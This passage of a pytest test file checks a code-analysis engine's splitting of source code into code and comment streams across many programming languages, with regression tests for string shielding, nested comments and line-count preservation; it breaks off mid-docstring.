import re
from unittest.mock import patch

import pytest
from _timing import assert_cpu_below, assert_scales_linearly

# Adjust this import to match your project structure
from gitgalaxy.core.prism import Prism, PrismError

# ==============================================================================
# MOCK MATRIX CALIBRATION
# ==============================================================================
# We mock the language and comment definitions so the tests run deterministically
# regardless of what is inside your actual language_standards.py file.

# #386: these used to be a fictional taxonomy ("mechanical_families",
# "c_style_comment", "single_line_only", "recursive_c_style",
# "column_sensitive") that never matched the real config
# (gitgalaxy_config.py's LEXICAL_FAMILY_HEURISTICS uses "lexical_families",
# and real per-language "lexical_family" values are standard_block/
# line_exclusive/recursive_block/positional_anchored/block_exclusive/
# non_lexical) -- every test in this file passed anyway, because they never
# exercised the real config, which is exactly how prism.py's total failure
# to strip comments for any language went undetected. Renamed to match
# reality so this class of drift can't silently recur.
MOCK_COMMENT_DEFS = {
    "lexical_families": {
        "standard_block": {"delimiters": ["//", "/*", "*/"]},
        "line_exclusive": {"delimiters": ["#"]},
        "recursive_block": {"delimiters": ["//", "/*", "*/"]},
        "positional_anchored": {"delimiters": []},
        # #2419: real LiveCode order -- [line #, line --, line //, block /*, block */]
        "multi_style_live": {"delimiters": ["#", "--", "//", "/*", "*/"]},
    }
}

MOCK_LANG_DEFS = {
    "c": {"lexical_family": "standard_block"},
    "python": {"lexical_family": "line_exclusive"},
    "rust": {"lexical_family": "recursive_block"},
    "cobol": {"lexical_family": "positional_anchored"},
    "markdown": {"lexical_family": "prose"},
    "html": {"lexical_family": "xml"},
    "php": {"lexical_family": "standard_block"},
    "livecode": {"lexical_family": "multi_style_live"},
    "assembly": {"lexical_family": "line_exclusive"},
}


@pytest.fixture
def prism_engine():
    """Initializes the Prism with a controlled, deterministic regex matrix."""
    # We patch the SHIELD_PATTERN just in case the standard library is missing it during test time
    with patch(
        "gitgalaxy.core.prism.PRISM_CONFIG",
        {
            "SHIELD_PATTERN": r'(?P<shield>"(?:\\.|[^"\\])*"|\'(?:\\.|[^\'\\])*\'|`(?:\\.|[^`\\])*`)',
            "PYTHON_DOC_PATTERN": r"(\"\"\"[\s\S]*?\"\"\"|\'\'\'[\s\S]*?\'\'\')",
            "PHP_HEREDOC_PATTERN": r"<<<[\'\"]?([a-zA-Z0-9_]+)[\'\"]?\n(?:.*\n)*?\s*\1;?",
            "POSITIONAL_ANCHORS": {"*", "C", "c", "/", "!"},
        },
    ):
        return Prism(comment_definitions=MOCK_COMMENT_DEFS, language_definitions=MOCK_LANG_DEFS)


# ==============================================================================
# TEST 1: THE BYPASS PROTOCOLS
# ==============================================================================
@pytest.mark.smoke
def test_prism_prose_bypass(prism_engine):
    """Proves that Markdown and XML are routed entirely to the Documentation stream."""
    content = "# Title\n\nThis is a markdown file.\nIt has no active logic."
    result = prism_engine.split_streams(content, primary_lang="markdown")

    assert result["code_stream"] == ""
    assert result["comment_stream"] == content
    assert result["coding_loc"] == 0
    assert result["doc_loc"] == 3


def test_prism_empty_content_short_circuits(prism_engine):
    """An empty content buffer must return the zeroed-out result shape directly, skipping all regex work."""
    result = prism_engine.split_streams("", primary_lang="python")
    assert result == {
        "code_stream": "",
        "comment_stream": "",
        "coding_loc": 0,
        "doc_loc": 0,
        "mitigations": [],
    }


def test_prism_catastrophic_failure_wraps_in_prism_error(prism_engine):
    """
    Stress test: if something inside the scan raises unexpectedly (not one
    of the specific, already-handled cases), split_streams must wrap it in a
    PrismError with the original exception chained -- never let a raw,
    unrelated exception type escape to the caller.
    """
    with patch.object(prism_engine, "_strip_segment_comments", side_effect=RuntimeError("simulated engine failure")):
        with pytest.raises(PrismError) as exc_info:
            prism_engine.split_streams("some code", primary_lang="python")

    assert "simulated engine failure" in str(exc_info.value)
    assert isinstance(exc_info.value.__cause__, RuntimeError)


def test_prism_metadata_guard(prism_engine):
    """Proves that Shebangs bypass the comment stripper and stay in the logic stream."""
    content = "#!/usr/bin/env python3\n# This is a comment\nprint('Hello')"
    result = prism_engine.split_streams(content, primary_lang="python")

    assert "#!/usr/bin/env python3" in result["code_stream"]
    assert "print('Hello')" in result["code_stream"]
    assert "# This is a comment" not in result["code_stream"]
    assert "This is a comment" in result["comment_stream"]


def test_prism_shell_shebang_is_a_comment(prism_engine):
    """#9462: a shell `#!` line is a comment, so its text is not in the code stream."""
    result = prism_engine.split_streams("#!/bin/sh set -euo pipefail\nrun\n", primary_lang="shell")

    assert "pipefail" not in result["code_stream"]
    assert "pipefail" in result["comment_stream"]
    assert "run" in result["code_stream"]
    assert result["coding_loc"] == 1
    assert result["code_stream"].split("\n")[1] == "run"  # line numbers stay aligned


# ==============================================================================
# TEST 2: STRING MASKING
# ==============================================================================
def test_prism_string_shield_protection(prism_engine):
    """Proves that string literals containing comment delimiters do not trigger the stripper."""
    content = (
        'let url = "https://github.com"; // Set the target URL\n'
        'let str_block = "/* DO NOT STRIP ME */";\n'
        "/* Real block comment */"
    )
    result = prism_engine.split_streams(content, primary_lang="c")

    code = result["code_stream"]
    docs = result["comment_stream"]

    assert "https://" + "github.com" in code
    assert "/* DO NOT STRIP ME */" in code
    assert "Set the target URL" in docs
    assert "Real block comment" in docs


def test_prism_livecode_string_has_no_backslash_escape(prism_engine):
    """
    #2419: LiveCode string literals have NO `\\` escapes -- `\\` is an ordinary
    character. The shared C-style `"(?:\\\\.|[^"\\\\])*"` mask misread `"\\"` (a
    real one-char string holding a backslash) as an escaped quote and, under
    re.S, ran the "string" to the next `"` many lines away -- desyncing every
    subsequent quote pair until a `/*` inside a later string literal
    (`"Android/*"`) opened a bogus block comment that blanked whole handlers.
    """
    content = (
        "on escapeLabel pLabel\n"
        '   replace quote with "\\" & quote in pLabel\n'  # `"\\"` == string containing one backslash
        "   return pLabel\n"
        "end escapeLabel\n"
        "\n"
        "on doFilter\n"
        '   filter tItems with "Android/*"\n'  # `/*` here must NOT open a block comment
        '   put "keep me" into tResult\n'
        "end doFilter\n"
    )
    result = prism_engine.split_streams(content, primary_lang="livecode")
    code = result["code_stream"]

    # Every handler boundary survives -- nothing was swallowed by a runaway string/comment.
    assert "on escapeLabel" in code
    assert "end escapeLabel" in code
    assert "on doFilter" in code
    assert "end doFilter" in code
    assert "keep me" in code or "tResult" in code


# ==============================================================================
# TEST 3: NESTED BLOCK PEELER
# ==============================================================================
def test_prism_nested_block_peeling(prism_engine):
    """Proves the iterative peel loop correctly extracts recursive block comments."""
    content = (
        "fn main() {\n"
        "    /* Outer comment\n"
        "       /* Inner comment */\n"
        "       Back to outer */\n"
        "    println!('Done');\n"
        "}"
    )
    result = prism_engine.split_streams(content, primary_lang="rust")

    code = result["code_stream"]
    docs = result["comment_stream"]

    assert "fn main() {" in code
    assert "println!('Done');" in code
    assert "Outer comment" not in code
    assert "Inner comment" in docs


def test_prism_nested_block_peeling_reads_the_real_lexical_families_key(prism_engine):
    """
    Regression test for a #386 follow-up: _strip_nested_comments() looked up
    self.lexical_families.get("recursive_c_style", ...) -- the OLD dead name,
    missed in the original rename pass -- and only "worked" because its
    hardcoded fallback default (["//", "/*", "*/"]) happened to coincidentally
    match "recursive_block"'s real delimiters. Using non-default delimiters
    here proves the lookup key itself is correct, not just the fallback.
    """
    prism_engine.lexical_families["recursive_block"] = {"delimiters": ["##", "<<", ">>"]}

    content = "fn main() {\n    << Outer << Inner >> Back to outer >>\n    do_work();\n}"
    result = prism_engine.split_streams(content, primary_lang="rust")

    assert "do_work();" in result["code_stream"]
    assert "Outer" not in result["code_stream"]
    assert "Inner" in result["comment_stream"]


# ==============================================================================
# TEST 4: POSITIONAL ANCHORS
# ==============================================================================
def test_prism_positional_anchors(prism_engine):
    """Proves legacy column-anchored and inline comments are handled correctly."""
    content = (
        "      * This is a COBOL column 7 comment\n"
        "       MOVE A TO B. *> This is an inline comment\n"
        "C This is a Fortran column 1 comment\n"
        "       X = 1 ! This is a Fortran inline comment"
    )

    prism_engine.POSITIONAL_ANCHORS = {"*", "C", "c", "!"}
    result = prism_engine.split_streams(content, primary_lang="cobol")

    code = result["code_stream"]
    docs = result["comment_stream"]

    assert "MOVE A TO B." in code
    assert "This is a COBOL column 7 comment" not in code
    assert "This is an inline comment" in docs


# #259: _strip_positional_comments split directly on `*>` / `!` / `"` with no
# string-literal shielding, unlike every other stripper in prism.py -- a
# delimiter-shaped char inside a literal was misread as a real inline comment,
# truncating the statement and leaving code_stream with a dangling quote.
def test_prism_positional_delimiter_inside_literal_is_shielded(prism_engine):
    """#259: `*>` / `!` inside a COBOL/Fortran string literal is not a comment."""
    # COBOL `*>` inside a "..." literal
    code, lits = prism_engine._strip_positional_comments(
        '       DISPLAY "Rate *> 5%" TO CONSOLE.\n       MOVE X TO Y.', cobol_mode=True
    )
    assert code == '       DISPLAY "Rate *> 5%" TO CONSOLE.\n       MOVE X TO Y.'
    assert lits == "\n"

    # COBOL `!` inside a "..." literal
    code, lits = prism_engine._strip_positional_comments(
        '       DISPLAY "Warning!" TO CONSOLE.\n       MOVE X TO Y.', cobol_mode=True
    )
    assert code == '       DISPLAY "Warning!" TO CONSOLE.\n       MOVE X TO Y.'
    assert lits == "\n"

    # Fortran `!` inside a '...' literal
    code, lits = prism_engine._strip_positional_comments("       PRINT *, 'Warning!'")
    assert code == "       PRINT *, 'Warning!'"
    assert lits == ""


def test_prism_positional_real_inline_comment_still_stripped(prism_engine):
    """#259 regression guard: a genuine inline `*>` / `!` comment (outside any
    literal) must still be routed to the comment stream after the fix."""
    code, lits = prism_engine._strip_positional_comments(
        '       MOVE "x" TO Y. *> real comment\n       X = 1 ! also real', cobol_mode=True
    )
    assert code.splitlines()[0].strip() == 'MOVE "x" TO Y.'
    assert "real comment" in lits
    assert code.splitlines()[1].strip() == "X = 1"
    assert "also real" in lits


def test_prism_positional_abap_quote_inside_string_literal_is_shielded(prism_engine):
    """#259: ABAP's `"` comment delimiter must not split a `'...'` literal that
    contains a `"`; a real trailing `"` comment is still stripped."""
    code, lits = prism_engine._strip_positional_comments(
        '    result = \'he said "hi"\'. " trailing comment', abap_mode=True
    )
    assert code.rstrip() == "    result = 'he said \"hi\"'."
    assert "trailing comment" in lits


@pytest.mark.parametrize(
    "line",
    [
        '    ri_html->add( |<td class="num" line-num="{ <ls_line>-new_num }"></td>| ).',  # `"` in template text
        '    rv = |say \\| "hi" \\{ x|.',  # escaped `|` and `{` in template text
        "    rv = `he said \"hi\"` && 'it''s \"x\"'.",  # backtick string and a doubled-quote text field
    ],
)
def test_prism_positional_abap_quote_inside_a_string_template_is_not_a_comment(prism_engine, line):
    """A `"` in a `|...|` string template's text (or a `` `...` `` string) is a character, not the inline comment
    marker: abapGit's `|<td class="num" line-num="{ <ls_diff_line>-new_num }">|` lines were cut at `class=`, losing
    the hole's field symbol and the statement period."""
    code, lits = prism_engine._strip_positional_comments(line + ' " real comment', abap_mode=True)
    assert code.rstrip() == line
    assert lits.strip() == '" real comment'


def test_prism_positional_abap_template_hole_spans_lines(prism_engine):
    """A template's `{ }` hole is code and may continue onto the next line: a `"` there is a comment again, and the
    template's text resumes after the hole closes on the later line."""
    src = (
        '    lv = |{ is_x-name " first part\n'
        '            } <b "y">|.\n'
        '    lv2 = 1. " end\n'
        "* full-line comment with |\n"
        "    lv3 = 'a'. \" c"
    )
    code, lits = prism_engine._strip_positional_comments(src, abap_mode=True)
    lines = code.split("\n")
    assert lines[0].rstrip() == "    lv = |{ is_x-name"
    assert lines[1].rstrip() == '            } <b "y">|.'
    assert lines[2].rstrip() == "    lv2 = 1."
    assert lines[3] == ""
    assert lines[4].rstrip() == "    lv3 = 'a'."
    assert "first part" in lits and '" end' in lits and "full-line comment" in lits


def test_prism_positional_abap_template_text_does_not_run_past_its_line(prism_engine):
    """An unclosed `|` (template text can not span lines) does not swallow the next line's comment."""
    code, lits = prism_engine._strip_positional_comments('    lv = |open "x\n    lv2 = 2. " c', abap_mode=True)
    assert code.split("\n")[0].rstrip() == '    lv = |open "x'
    assert code.split("\n")[1].rstrip() == "    lv2 = 2."
    assert '" c' in lits


# ==============================================================================
# TEST 5: HARDENED PYTHON DOCSTRINGS
# ==============================================================================
def test_prism_python_docstring_extraction(prism_engine):
    """Proves multi-line string literals acting as docstrings are extracted."""
    content = 'def compute_hash():\n    """\n    This is a module docstring.\n    """\n    return True'
    result = prism_engine.split_streams(content, primary_lang="python")

    assert "def compute_hash():" in result["code_stream"]
    assert "This is a module docstring." in result["comment_stream"]


# ==============================================================================
# TEST 6: FORMAT & METADATA BYPASSES
# ==============================================================================
def test_prism_format_and_xml_bypass(prism_engine):
    """Proves unknown and unparsable languages skip the scanner entirely."""
    content = "some raw code // comment"
    res_unknown = prism_engine.split_streams(content, primary_lang="undeterminable")
    assert res_unknown["code_stream"] == content
    assert res_unknown["comment_stream"] == ""

    # We use chr() to prevent the HTML comment from vanishing when copying
    xml_content = "<?xml version='1.0'?>\n<data>" + chr(60) + "!-- comment --" + chr(62) + "</data>"
    res_xml = prism_engine.split_streams(xml_content, primary_lang="xml")
    assert res_xml["code_stream"] == ""
    assert chr(60) + "!-- comment --" + chr(62) in res_xml["comment_stream"]

    php_content = "<?php\n// This is a comment\n$x = 1;"
    res_php = prism_engine.split_streams(php_content, primary_lang="php")
    assert "<?php" in res_php["code_stream"]


# ==============================================================================
# TEST 7: PHP HEREDOC STRINGS
# ==============================================================================
def test_prism_php_string_extraction(prism_engine):
    """Proves PHP Heredoc strings leave the code stream and (#9640) do NOT reach the comment stream: a heredoc is data."""
    prism_engine.languages["php"] = {"lexical_family": "standard_block"}
    prism_engine.PHP_HEREDOC_PATTERN = re.compile(r"<<<[\'\"]?([a-zA-Z0-9_]+)[\'\"]?\n(?:.*\n)*?\s*\1;?", re.M)

    content = "<?php\n$a = <<<EOT\nMassive Text\nEOT;\n// comment"
    res = prism_engine.split_streams(content, primary_lang="php")

    assert "<<<EOT" not in res["code_stream"]
    assert '""' in res["code_stream"]
    assert "Massive Text" not in res["comment_stream"]
    assert "comment" in res["comment_stream"]


# ==============================================================================
# TEST 8: EMBEDDED PARTITIONING & BALANCED END ESCAPING
# ==============================================================================
def test_prism_embedded_partitioning_and_escaping(prism_engine):
    """Proves the Embedded Triggers accurately isolate languages."""
    prism_engine.EMBEDDED_TRIGGERS = [
        {
            "trigger": re.compile(r"<script>", re.I),
            "end": re.compile(r"</script>", re.I),
            "target": "javascript",
            "pair": None,
        },
        {
            "trigger": re.compile(r"\{", re.I),
            "end": None,
            "target": "css",
            "pair": ("{", "}"),
        },
    ]

    prism_engine.EMBEDDED_LOOKAHEAD_LIMIT = 20
    html_content = "<html><script>let x = 1; // js"
    res1 = prism_engine.split_streams(html_content, primary_lang="html")
    assert "let x = 1;" in res1["code_stream"]

    prism_engine.EMBEDDED_LOOKAHEAD_LIMIT = 50000
    css_content = r"body { content: 'escaped \}'; /* comment */ }"
    idx = prism_engine._find_balanced_end(css_content, 5, "{", "}")

    assert css_content[idx - 1] == "}"


# ==============================================================================
# TEST 9: DYNAMIC REGEX MATRIX CALIBRATION
# ==============================================================================
def test_prism_regex_matrix_calibration_edge_cases():
    """Proves all complex and fallback regex families compile correctly."""

    # We construct HTML comments dynamically to completely bypass UI clipboard erasing
    html_open = chr(60) + "!--"
    html_close = "--" + chr(62)

    # 1. Primary Branches (Full Delimiter Sets)
    primary_families = {
        "line_exclusive": {"delimiters": ["#", "<#", "#>"]},
        "multi_style_dash": {"delimiters": ["--", html_open, html_close, "{-", "-}"]},
        "embedded_syntax": {"delimiters": ["//", "/*", "*/", "#"]},
        "empty_delim": {"delimiters": []},
    }

    engine_primary = Prism(
        comment_definitions={"lexical_families": primary_families},
        language_definitions={},
    )

    assert "line_exclusive" in engine_primary.REGEX_MATRIX
    assert "multi_style_dash" in engine_primary.REGEX_MATRIX
    assert re.escape("{-") in engine_primary.REGEX_MATRIX["multi_style_dash"].pattern
    assert "embedded_syntax" in engine_primary.REGEX_MATRIX
    # Regression for #258: confirms the 4th delimiter ("#") wasn't silently
    # dropped by the unreachable duplicate elif branch.
    assert "#" in engine_primary.REGEX_MATRIX["embedded_syntax"].pattern

    # 2. Fallback Branches (Partial Delimiter Sets)
    fallback_families = {
        "multi_style_dash": {"delimiters": ["--", html_open, html_close]},
        "embedded_syntax": {"delimiters": ["//", "/*", "*/"]},
    }

    engine_fallback = Prism(
        comment_definitions={"lexical_families": fallback_families},
        language_definitions={},
    )

    assert "multi_style_dash" in engine_fallback.REGEX_MATRIX

    # We check if the safely escaped version of '


def test_prism_embedded_syntax_fourth_delimiter_not_dropped(prism_engine):
    """
    Regression test for #258: an embedded_syntax family configured with a
    4th delimiter must actually use it when stripping comments, not silently
    lose it to an unreachable duplicate elif branch.
    """
    prism_engine.languages["configlang"] = {"lexical_family": "embedded_syntax"}
    prism_engine.lexical_families["embedded_syntax"] = {"delimiters": ["//", "/*", "*/", "#"]}
    prism_engine.REGEX_MATRIX = prism_engine._compile_regex_matrix()

    content = "value = 1 # this is a hash comment\nother = 2"
    result = prism_engine.split_streams(content, primary_lang="configlang")

    assert "value = 1" in result["code_stream"]
    assert "this is a hash comment" in result["comment_stream"]
    assert "this is a hash comment" not in result["code_stream"]


# ==============================================================================
# TEST 9.5: THE REAL CONFIG, NOT THE MOCK (#386)
# ==============================================================================
def test_prism_strips_comments_against_the_real_config():
    """
    Regression test for #386: every other test in this file drives Prism
    through MOCK_COMMENT_DEFS/MOCK_LANG_DEFS, which used to be a fictional,
    internally-consistent taxonomy that never matched the real
    gitgalaxy_config.py/language_standards.py config -- meaning NONE of them
    would have caught prism.py's total failure to strip comments for any of
    the 58 real languages. This test wires up the REAL config instead, and
    proves comment stripping actually works for one language per real family
    (standard_block, line_exclusive, recursive_block, positional_anchored).
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)

    # standard_block (C)
    result = real_prism.split_streams("// a comment\nint main() {\n    /* block */\n    return 0;\n}\n", "c")
    assert "a comment" not in result["code_stream"]
    assert "a comment" in result["comment_stream"]

    # line_exclusive (Python)
    result = real_prism.split_streams("x = 1  # a comment\ny = 2\n", "python")
    assert "a comment" not in result["code_stream"]
    assert "a comment" in result["comment_stream"]

    # recursive_block (Rust)
    result = real_prism.split_streams("fn main() {\n    // a comment\n}\n", "rust")
    assert "a comment" not in result["code_stream"]
    assert "a comment" in result["comment_stream"]

    # positional_anchored (COBOL)
    result = real_prism.split_streams("       IDENTIFICATION DIVISION.\n      * a comment\n", "cobol")
    assert "a comment" not in result["code_stream"]
    assert "a comment" in result["comment_stream"]

    # jcl (#2610): nominally line_exclusive but with a deliberately empty
    # delimiter list (`//` prefixes every statement too), served by its own
    # whole-line `//*` stripper instead
    result = real_prism.split_streams("//* a comment\n//STEP1   EXEC PGM=IEFBR14\n", "jcl")
    assert "a comment" not in result["code_stream"]
    assert "a comment" in result["comment_stream"]
    assert "EXEC PGM=IEFBR14" in result["code_stream"]


def test_prism_jcl_comment_stripping_details():
    """
    #2610: JCL `//*` whole-line comments move to the comment stream while
    everything `//`-statement-shaped stays code -- including the ten JES3
    control statements (`//*MAIN` etc.), which share the comment's prefix
    but are real statements (uppercase-only, hence the guard being
    case-sensitive while a lowercase `//*main ...` prose comment still
    strips). Line count must be preserved so downstream spatial line
    numbers stay aligned with the raw file.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    deck = (
        "//* banner comment\n"
        "//*MAIN CLASS=A\n"
        "//*main lowercase prose comment\n"
        "//ROSETTA JOB\n"
        "//STEP1   EXEC PGM=IEFBR14\n"
        "//SYSIN   DD *\n"
        "SET X=1 payload line, not JCL\n"
        "/*\n"
    )
    result = real_prism.split_streams(deck, "jcl")
    code, comments = result["code_stream"], result["comment_stream"]

    assert "banner comment" not in code and "banner comment" in comments
    assert "lowercase prose comment" not in code and "lowercase prose comment" in comments
    # JES3 control statement stays code, never a "comment"
    assert "//*MAIN CLASS=A" in code and "//*MAIN" not in comments
    # ordinary statements, inline SYSIN payload, and the /* delimiter stay code
    assert "//ROSETTA JOB" in code and "EXEC PGM=IEFBR14" in code
    assert "payload line" in code and "/*" in code
    # line alignment: stripped lines are blanked, not deleted
    assert code.count("\n") == deck.count("\n")


def test_prism_sub_families_fix_the_standard_block_delimiter_gap():
    """
    Regression test for #621: sqlite, lua, haskell, powershell, and perl were
    all classified "standard_block" but don't use its C-style // and /* */
    delimiters -- they got ZERO comment stripping (empirically confirmed
    against the real config before this fix). The initial attempted fix
    (adding all 9 of standard_block's configured delimiter tokens to one
    shared regex) was rejected: it corrupted real C-family code, since `--`
    is a decrement operator and `#` is a preprocessor directive in that
    family, not a comment marker. The actual fix splits these 5 languages
    into their own families (multi_style_dash, embedded_syntax,
    recursive_block_haskell) or an existing compatible one (line_exclusive
    for perl), so standard_block's regex is never shared with them.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)

    line_comment_cases = {
        "sqlite": "SELECT 1;\n-- a secret comment\nSELECT 2;\n",
        "lua": "print(1)\n-- a secret comment\nprint(2)\n",
        "haskell": "main = do\n  -- a secret comment\n  print 1\n",
        "powershell": "Write-Host 1\n# a secret comment\nWrite-Host 2\n",
        "perl": "print 1;\n# a secret comment\nprint 2;\n",
    }
    for lang, code in line_comment_cases.items():
        result = real_prism.split_streams(code, lang)
        assert "a secret comment" not in result["code_stream"], f"{lang}: line comment leaked into code_stream"
        assert "a secret comment" in result["comment_stream"], f"{lang}: line comment was not captured"

    block_comment_cases = {
        "sqlite": ("SELECT 1;\n/* block secret */\nSELECT 2;\n", "block secret"),
        "lua": ("print(1)\n--[[\nblock secret\nspans lines\n]]\nprint(2)\n", "block secret"),
        "haskell": ("main = do\n  {- block secret -}\n  print 1\n", "block secret"),
        "powershell": ("Write-Host 1\n<# block secret #>\nWrite-Host 2\n", "block secret"),
    }
    for lang, (code, needle) in block_comment_cases.items():
        result = real_prism.split_streams(code, lang)
        assert needle not in result["code_stream"], f"{lang}: block comment leaked into code_stream"
        assert needle in result["comment_stream"], f"{lang}: block comment was not captured"


def test_prism_haskell_block_comments_actually_nest():
    """
    Regression test for #621: Haskell's own language_standards.py comment
    explicitly says its {- -} blocks "strictly support recursive nesting" --
    unlike sqlite/lua's flat delimiter handling, Haskell needed the same
    iterative inside-out peel algorithm recursive_block already uses for
    Rust/Swift/Dart/Scala, just with Haskell's -- / {- / -} tokens instead
    of C-style ones (family "recursive_block_haskell").
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)
    result = real_prism.split_streams(
        "main = do\n  {- outer {- inner secret -} still outer secret -}\n  print 1\n",
        "haskell",
    )
    assert "outer secret" not in result["code_stream"]
    assert "inner secret" not in result["code_stream"]
    assert "inner secret" in result["comment_stream"]
    assert "outer secret" in result["comment_stream"]


def test_prism_issue_1532_nested_comment_stripping_preserves_line_count():
    """
    Regression test for #1532: `_strip_nested_comments()` -- shared by every
    "recursive_block"/"recursive_block_haskell"/"recursive_block_lisp"
    language (rust, swift, scala, haskell, scheme) -- used to remove a block
    comment's matched span outright (`protected_code[:start_idx] +
    protected_code[end_match.end():]`) instead of replacing it with an equal
    number of newlines the way the generic REGEX_MATRIX stripper's own
    `strip_callback` already does. That silently deleted every newline the
    comment itself spanned, so every function AFTER even one multi-line
    block comment anywhere earlier in the file got attributed to the wrong,
    too-early `start_line` -- cumulative for each such comment. Confirmed on
    the real language-crucible pandoc corpus (`App.hs`): a single 11-line
    Haddock header comment at the top of the file shifted every later
    function's recorded start_line by exactly -10 for the rest of the file
    (`writeFnBinary` at true line 420 was recorded at 410, etc.) -- not
    "attributed to the wrong prior function" as originally hypothesized, but
    a straight global line-count drift.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)

    cases = {
        "rust": "/*\n * multi\n * line\n * block\n */\nfn foo() {}\n",
        "swift": "/*\n * multi\n * line\n * block\n */\nfunc foo() {}\n",
        "scala": "/*\n * multi\n * line\n * block\n */\ndef foo(): Unit = {}\n",
        "haskell": "{- \n multi\n line\n block\n-}\nfoo :: Int\nfoo = 1\n",
        "scheme": "#| \n multi\n line\n block\n|#\n(define (foo) 1)\n",
    }
    for lang, code in cases.items():
        result = real_prism.split_streams(code, lang)
        code_stream = result["code_stream"]
        assert code_stream.count("\n") == code.count("\n"), (
            f"{lang}: block comment stripping changed the line count "
            f"({code_stream.count(chr(10))} vs {code.count(chr(10))} newlines) -- "
            "this silently shifts every later function's start_line"
        )
        # The line the code AFTER the comment sits on must be unmoved.
        assert code_stream.splitlines()[-1].strip() == code.splitlines()[-1].strip(), (
            f"{lang}: the line following the block comment moved to a different line index"
        )


def test_prism_issue_1954_form_feed_in_comment_preserves_line_count():
    """
    Regression test for #1954: `_strip_single_line_comments()` (the stripper for
    the whole "line_exclusive" family -- python, ruby, shell, assembly, ~20
    languages) split its input with `str.splitlines()`, which breaks on far more
    than "\\n"/"\\r\\n" -- vertical tab, form feed, the file/group/record
    separators, NEL, U+2028/U+2029. Any of those inside a physical line (most
    often inside a comment -- Cosmopolitan libc's `ape.S` uses form feed as a
    deliberate page-break idiom) became a literal "\\n" on rejoin, so every
    downstream `start_line` drifted by the cumulative count of such characters
    (confirmed on `assembly/cosmopolitan/ape.S`: `kernel` recorded at 1752 vs
    the real 1743, +9 == the 9 form feeds before it).
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)

    ff, vt = "\x0c", "\x0b"
    cases = {
        "python": f"a = 1  # banner{ff}still the same physical line\nb = 2\nc = 3\n",
        "shell": f"A=1  # note{ff}{vt}more banner\nB=2\nC=3\n",
        "ruby": f"x = 1  # doc{ff}page marker\ny = 2\nz = 3\n",
    }
    for lang, code in cases.items():
        result = real_prism.split_streams(code, lang)
        code_stream = result["code_stream"]
        assert code_stream.count("\n") == code.count("\n"), (
            f"{lang}: a form feed / vertical tab inside a comment added a phantom newline "
            f"({code_stream.count(chr(10))} vs {code.count(chr(10))}) -- drifts every later start_line"
        )

    # CR / CRLF input must still collapse to one newline each (as splitlines did).
    crlf = "p = 1  # c\r\nq = 2\r\nr = 3\r\n"
    cs = real_prism.split_streams(crlf, "python")["code_stream"]
    assert cs.count("\n") == 3, f"CRLF round-trip changed the line count: {cs.count(chr(10))}"
    assert "\r" not in cs, "a stray carriage return leaked into the code stream"


def test_prism_livecode_multi_style_live_comments():
    """
    Regression test for #708: livecode uses both classic xTalk line comments (--),
    modern script server comments (#), LiveCode Builder comments (//), and
    C-style blocks (/* */).
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)

    code = "put 1 into x\n-- secret dash comment\n# secret hash comment\n// secret slash comment\n/* secret block comment */\nput 2 into x"
    result = real_prism.split_streams(code, "livecode")

    assert "secret dash comment" not in result["code_stream"]
    assert "secret hash comment" not in result["code_stream"]
    assert "secret slash comment" not in result["code_stream"]
    assert "secret block comment" not in result["code_stream"]

    assert "secret dash comment" in result["comment_stream"]
    assert "secret hash comment" in result["comment_stream"]
    assert "secret slash comment" in result["comment_stream"]
    assert "secret block comment" in result["comment_stream"]


def test_prism_standard_block_c_family_unaffected_by_sub_family_split():
    """
    Regression guard for #621: splitting sqlite/lua/haskell/powershell/perl
    out of "standard_block" must not change stripping behavior for the ~24
    C-style languages that remain in it -- especially `--` (decrement
    operator) and `#` (preprocessor directive), both of which the rejected
    first-attempt fix broke by treating them as shared comment tokens.
    """
    from gitgalaxy.standards.gitgalaxy_config import LEXICAL_FAMILY_HEURISTICS
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    real_prism = Prism(LEXICAL_FAMILY_HEURISTICS, LANGUAGE_DEFINITIONS)

    cpp_code = (
        "int main() {\n"
        "    int i = 10;\n"
        "    while (i-- > 0) {\n"
        "        do_something(i);\n"
        "    }\n"
        "    #include <vector>\n"
        "    return 0;\n"
        "}\n"
    )
    result = real_prism.split_streams(cpp_code, "cpp")
    assert "i-- > 0" in result["code_stream"], "C-family decrement operator was corrupted"
    assert "#include <vector>" in result["code_stream"], "C-family preprocessor directive was corrupted"

    for lang, code in {
        "c": "// a comment\nint main() {\n    /* a block comment */\n    return 0;\n}\n",
        "javascript": "// a comment\nfunction f() {\n  /* a block comment */\n  return 1;\n}\n",
    }.items():
        result = real_prism.split_streams(code, lang)
        assert "a comment" not in result["code_stream"]
        assert "a comment" in result["comment_stream"]
        assert "a block comment" not in result["code_stream"]
        assert "a block comment" in result["comment_stream"]


def test_prism_dash_comment_string_literal_shielding():
    """
    Regression guard for #621: a '--' or '#' sequence inside a real string
    literal must still be shielded from the new multi_style_dash/
